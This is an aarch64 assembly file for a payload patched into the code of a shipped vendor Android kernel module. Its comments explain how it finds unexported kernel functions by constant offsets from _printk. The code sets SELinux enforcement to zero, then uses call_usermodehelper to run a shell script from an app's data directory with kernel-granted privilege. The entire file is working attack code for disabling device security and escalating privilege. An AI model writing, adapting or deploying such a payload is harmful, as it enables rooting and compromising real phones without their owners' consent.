/*
 * dfr0 module body (aarch64), assembled at offset 0 and transplanted into the
 * skeleton's dead ost_write region (.text+0x10c, 0x15c bytes).
 *
 * Why it is not C: this module is not compiled against a kernel tree.  It is a
 * shipped vendor module with its .text replaced byte by byte, so the only
 * imports it can use are the ones already in its __versions.  Instead of adding
 * symbols, the two usermodehelper entry points are reached by constant distance
 * from _printk -- all three live in the same vmlinux image, so the delta is
 * KASLR-invariant:
 *
 *     _printk                     ffffffc0081fe240
 *     call_usermodehelper_setup   ffffffc0081694d8   -0x94d68
 *     call_usermodehelper_exec    ffffffc008169ea0   -0x943a0
 *
 * What it does, in order:
 *   1. selinux_state.enforcing = 0   (selinux_state = _printk + 0x2b25eb8)
 *   2. call_usermodehelper_setup/exec("/system/bin/sh",
 *        ["sh", "/data/user_de/0/<pkg>/files/df-handoff.sh"], ["PATH=/system/bin"], ...)
 *
 * Step 1 has to come first: the helper is a userspace exec from init, and until
 * enforcing is 0 that exec would be denied by policy (the script lives in app
 * data).  UMH_WAIT_EXEC (1) not 0 -- the module must not return before the
 * helper has actually been exec'd.
 *
 * There is deliberately no command string: argv is built on the stack at run
 * time, so the blob needs no pointer arrays and therefore no relocations beyond
 * the single _printk literal.
 */
    .arch armv8-a
    .text
    .global df_start

df_start:
    // &_printk lives in x19, not x9: x0-x18 are caller-saved, so the value is
    // gone after call_usermodehelper_setup returns.  Measured 2026-11-05 23:23:
    // x11 still held the *pre-call* value, blr went to 0x15fc961 and the kernel
    // took an oops with "Code: bad PC value" inside do_init_module.
    stp     x19, x20, [sp, #-16]!
    ldr     x19, lit_printk         // ABS64 relocated by the loader

    // selinux_state = _printk + 0x2b25eb8; enforcing = 0
    movz    x1, #0x5eb8
    movk    x1, #0x2b2, lsl #16
    add     x0, x19, x1
    strb    wzr, [x0]

    // x10 = call_usermodehelper_setup = _printk - 0x94d68
    movz    x10, #0x4d68
    movk    x10, #0x9, lsl #16
    sub     x10, x19, x10

    // argv/envp on the stack: {sh, script, NULL}, {PATH, NULL}
    sub     sp, sp, #48
    adr     x0, s_sh
    str     x0, [sp]
    adr     x0, s_script
    str     x0, [sp, #8]
    str     xzr, [sp, #16]
    adr     x0, s_env
    str     x0, [sp, #24]
    str     xzr, [sp, #32]

    adr     x0, s_sh                // path
    mov     x1, sp                  // argv
    add     x2, sp, #24             // envp
    mov     w3, #0xcc0              // GFP_KERNEL
    mov     x4, xzr                 // init
    mov     x5, xzr                 // cleanup
    mov     x6, xzr                 // data
    blr     x10

    cbz     x0, done                // setup failed -> keep the module, do not exec

    // x11 has to be recomputed here: the call above clobbered it.
    movz    x11, #0x43a0
    movk    x11, #0x9, lsl #16
    sub     x11, x19, x11
    mov     w1, #1                  // UMH_WAIT_EXEC
    blr     x11

done:
    add     sp, sp, #48
    ldp     x19, x20, [sp], #16
    mov     w0, wzr
    ret

    .balign 8
lit_printk:
    .quad   0
s_sh:
    .asciz  "/system/bin/sh"
    .balign 8
s_script:
    .asciz  "/data/user_de/0/io.github.ghostlock.dace/files/df-handoff.sh"
    .balign 8
s_env:
    .asciz  "PATH=/system/bin"
    .balign 8
df_end:
